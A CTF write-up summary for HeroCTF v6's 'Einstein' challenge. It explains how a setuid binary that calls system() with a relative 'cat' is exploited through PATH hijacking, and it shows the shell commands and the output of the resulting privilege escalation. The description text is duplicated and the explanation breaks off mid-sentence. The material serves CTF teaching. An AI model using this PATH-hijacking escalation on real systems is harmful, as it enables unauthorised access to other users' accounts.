# Einstein

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C3D10F8D4D6FBAA3`
> Repository: HeroCTF/HeroCTF_v6
> Original path: Misc/Einstein/README.md
> Source: https://github.com/HeroCTF/HeroCTF_v6/blob/2908eb81a8677da569a6a6b0007de8afcda3de20/Misc/Einstein/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** HeroCTF V 6
**Difficulty:** 

## Description

1. The laws of physics are the same for all observers in any inertial frame of reference relative to one another (principle of relativity). 2. The speed of light in vacuum is the same for all observers, regardless of their relative motion or of the motion of the light source. Source: https://en.wikipedia.org/wiki/Theory_of_relativity Credentials: user:password Deploy on deploy.heroctf.fr Format : <REDACTED_FLAG> Author : Log_s

## Concept

1. The laws of physics are the same for all observers in any inertial frame of reference relative to one another (principle of relativity). 2. The speed of light in vacuum is the same for all observers, regardless of their relative motion or of the motion of the light source. Source: https://en.wikipedia.org/wiki/Theory_of_relativity Credentials: user:password Deploy on deploy.heroctf.fr Format : <REDACTED_FLAG> Author : Log_s

## Objective

Reproduce the documented solution for Einstein and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Write Up

## Tools

file

## Phases

### analysis: Write Up

The learn binary essentially does two things : 1. Set the real and effective user id to the effective user id. 2. Read a file located in Einstein's home directory. The important part to spot here, is the way the file is read. The system syscall is used with the relative path of cat. This means that the program will go through the $PATH environment variable to find the first matching binary. The correct way to write this would have been to call /bin/cat instead of cat (well actually, the correct

**Expected:** user@einstein:~$ id
uid=1000(user) gid=1000(user) groups=1000(user),100(users)
user@einstein:~$ echo "bash" > /tmp/cat
user@einstein:~$ chmod +x /tmp/cat
user@einstein:~$ PATH=/tmp:$PATH ./learn
Welcome to this physics course! All information on this course is not copied from the internet without fact check and is completely riginal.

===================================

bash: /home/user/.bashrc: Permission denied
einstein@einstein:~$ id
uid=1001(einstein) gid=1000(user) groups=1000(user),100(users)

## Source

- Repository: `HeroCTF/HeroCTF_v6`
- Path: `Misc/Einstein/README.md`
- Commit: `2908eb81a8677da569a6a6b0007de8afcda3de20`
- URL: https://github.com/HeroCTF/HeroCTF_v6/blob/2908eb81a8677da569a6a6b0007de8afcda3de20/Misc/Einstein/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
